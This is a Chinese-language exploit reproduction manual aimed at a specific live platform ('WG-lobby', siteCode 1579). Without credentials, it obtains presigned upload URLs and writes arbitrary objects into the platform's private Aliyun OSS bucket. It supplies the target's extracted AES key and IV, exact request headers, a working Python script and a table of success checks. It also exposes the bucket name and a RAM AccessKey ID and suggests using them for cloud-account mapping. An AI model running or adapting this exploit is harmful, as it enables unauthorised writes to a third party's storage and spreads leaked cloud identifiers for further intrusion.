# WG-lobby siteCode=1579 · /hall/api/finance/upload/presigned/urls 零凭据预签名 PUT（复现手册）

## 0. 结论（一句话）
零凭据（无账号/无 token）→ 拿到平台私有 OSS 桶 `cfwyba-1579-ppp`（cn-hongkong）的**预签名 PUT URL** → 按响应 headers 原样回填 PUT **真实落盘**。
上限：匿名向平台私有桶写任意二进制对象；objectKey 服务端固定、路径/后缀不可控、private ACL 不可匿名读、不可覆盖 → 不是 getshell，也不是门户接管。

## 1. 指纹 / 前置
- 入口：`POST /hall/api/finance/upload/presigned/urls`
- 业务头：`siteCode: 1579`、`currency: USDT`、`x-data-mode: chipher`、`Content-Type: text/plain`
- 体与响应：前端 LB 加密类 AES-128-CBC
  - key（无 token 实例）：ASCII `46233ef7d5e864a0` —— **必须从目标自己的 SPA bundle 取，不同租户可能不同**
  - IV：ASCII `5421698523412578`（该家族固定）
  - 请求 padding：**ZeroPadding**；错误 key → `4105100` 参数错误
- 本机有系统代理时必须 `requests(trust_env=False)` / `curl --noproxy '*'`，否则拿到代理页造成假 200

## 2. 完整请求链（3 步）

### 2.1 造密文体
```
JSON: {"deviceFingerprint":"p","fileInfos":[{"fileName":"a.png","fileType":"image/png","fileSize":13,"fileMD5":"<base64(md5(body))>"}]}
body = base64( AES-128-CBC-ZeroPadding(JSON, key, IV) )
```
要点：`fileMD5` 必须 **base64(md5(body))**；传 hex 会让服务端签出 hex 的 Content-MD5 → PUT `400 InvalidDigest`。

### 2.2 取预签名 URL
```
POST /hall/api/finance/upload/presigned/urls HTTP/1.1
Host: <TARGET>
siteCode: 1579
currency: USDT
x-data-mode: chipher
Content-Type: text/plain

<base64 密文>
```
响应同样是 AES 密文，解密后（示例回显，签名参数已截断）：
```json
{"code":1,"msg":"返回成功","data":[{
  "objectKey":"external-upload/finance/upload/user-163509563/<md5>.png",
  "path":"/external-upload/finance/upload/user-163509563/<md5>.png?x-oss-credential=LTAI5tJGbu4ubAvnHEshRGsB%2F20261113%2Fcn-hongkong%2Foss%2Faliyun_v4_request&x-oss-expires=3600&x-oss-signature=<hex>&x-oss-signature-version=OSS4-HMAC-SHA256",
  "headers":{
    "Content-MD5":"K4fn9uZGVcjge65WLnSX3g==",
    "Content-Type":"image/png",
    "Cache-Control":"max-age=86400",
    "x-oss-forbid-overwrite":"true",
    "x-oss-meta-oss3-content-md5":"<32hex>",
    "x-oss-object-acl":"private"
  }
}]}
```
- 桶：`cfwyba-1579-ppp`（region `cn-hongkong`）
- `x-oss-credential` 第一段即平台 RAM **AccessKey ID**（`LTAI5t...` 20 位），仅标识、无 SK，不能直接调 API，但可作云账号测绘线索

### 2.3 PUT 落盘
```
PUT https://cfwyba-1579-ppp.oss-accelerate.aliyuncs.com/external-upload/finance/upload/user-163509563/<md5>.png?<signed query> HTTP/1.1
Content-MD5: K4fn9uZGVcjge65WLnSX3g==
Content-Type: image/png
Cache-Control: max-age=86400
x-oss-forbid-overwrite: true
x-oss-meta-oss3-content-md5: <32hex>
x-oss-object-acl: private

<13 字节原始文件>
```
成功：`HTTP 200`，`ETag="2B87E7F6E64655C8E07BAE562E7497DE"` == 本地 MD5 大写。

## 3. 复现脚本（骨架）
```python
import base64, hashlib, json, requests
from Crypto.Cipher import AES

BASE = "https://<TARGET>"           # 含端口，如 http://host:12478 或 https://<cdn域>
KEY  = b"46233ef7d5e864a0"          # 从目标 bundle 取
IV   = b"5421698523412578"          # 家族固定

body = open("t.png", "rb").read()
md5_b64 = base64.b64encode(hashlib.md5(body).digest()).decode()

payload = {"deviceFingerprint": "p", "fileInfos": [{
    "fileName": "a.png", "fileType": "image/png",
    "fileSize": len(body), "fileMD5": md5_b64,
}]}
raw = json.dumps(payload, separators=(",", ":")).encode()
raw += b"\x00" * ((16 - len(raw) % 16) % 16)          # ZeroPadding
cipher = base64.b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(raw)).decode()

s = requests.Session(); s.trust_env = False
r = s.post(BASE + "/hall/api/finance/upload/presigned/urls", data=cipher, verify=False,
           headers={"siteCode": "1579", "currency": "USDT",
                    "x-data-mode": "chipher", "Content-Type": "text/plain"})
# 响应也是密文：ZeroPadding 可能带尾 \x00，用 rstrip(b"\x00") 后再 json
d = json.loads(AES.new(KEY, AES.MODE_CBC, IV).decrypt(base64.b64decode(r.content)).rstrip(b"\x00"))["data"][0]

hosts = ["https://cfwyba-1579-ppp.oss-accelerate.aliyuncs.com",
         "https://cfwyba-1579-ppp.oss-cn-hongkong.aliyuncs.com"]
r2 = s.put(hosts[0] + d["path"], data=body, headers=d["headers"], verify=False)
print(r2.status_code, r2.headers.get("ETag"), hashlib.md5(body).hexdigest().upper())
```

## 4. 判据表
| 现象 | 含义 |
|---|---|
| PUT `200` 且 `ETag == MD5(body).upper()` | 对象真实落盘，漏洞成立 |
| 换端点（accelerate ↔ oss-cn-hongkong）同 path 再 PUT → `409 {"Code":"FileAlreadyExists"}` | 反证前次写入已生效 |
| 未签名 `GET <对象>` → `403 {"Code":"AccessDenied"}` | 对象 private ACL，未签名不可读（限定利用上限） |
| 改 path/objectKey 保留签名 → `403 SignatureDoesNotMatch` | 签名绑定 path，不可挪用到别的对象 |
| POST 解密失败 / `4105100` | key 或 padding 错（本家族请求 ZeroPadding） |
| PUT `400 InvalidDigest` | fileMD5 传了 hex，必须 base64(md5(body)) |
| PUT `403 SignatureDoesNotMatch` | headers 未全集回填（漏 x-oss-meta-oss3-content-md5 / x-oss-object-acl 等） |
| 200 但正文是代理页 | 走了系统代理，改用 trust_env=False |

## 5. 边界（重要，避免误判）
- **objectKey 服务端固定**：`external-upload/finance/upload/user-<服务端分配匿名uid>/<md5(body)>.<ext>`；`fileName` 参数被忽略（实测 `../../index.html`、`x.php.png` 都返回同一 key），后缀由 `fileType` 决定 → 写不了 html/php 等可执行后缀，不能覆盖门户静态对象。
- **不可覆盖**：`x-oss-forbid-overwrite: true`；换内容即换 MD5 换新 objectKey。
- **不可匿名读**：`x-oss-object-acl: private`，未签名 GET 403；写入者可在 3600s 内凭自己拿到的签名参数读回。
- **不是桶 ACL 公开写**：只有这个预签名签发接口，不能列目录、不能删他人对象。
- 实际影响：匿名向平台私有桶写入任意二进制对象（存储/带宽消耗、向私密目录投放素材）+ 泄露平台 AK ID 与 region（可与其他泄露面拼 AK/SK、做云账号测绘）。

## 6. 与同族条目的关系
- kb id=3：同路径 `finance/upload/presigned/urls` 的通用打法（key/IV/ZeroPadding/base64 fileMD5/headers 回填全套），siteCode=3316 实例。
- kb id=626：`/hall/api/backstage/upload` 家族（claim/feedback/pay/KYC_HIP），跨租户 siteCode 枚举；其中 siteCode=1579 在**那个网关集群**回 `41000 currency has been closed`，说明本例 1579 属于另一套网关/CDN 集群（sdwu 落地域），两套集群各自有独立的桶与 AK。
- 本条独有价值：1579 实例的桶 `cfwyba-1579-ppp`、AK `LTAI5tJGbu4ubAvnHEshRGsB`、cn-hongkong，以及「objectKey 不可控 → 排除门户接管」的完整阴性证据链。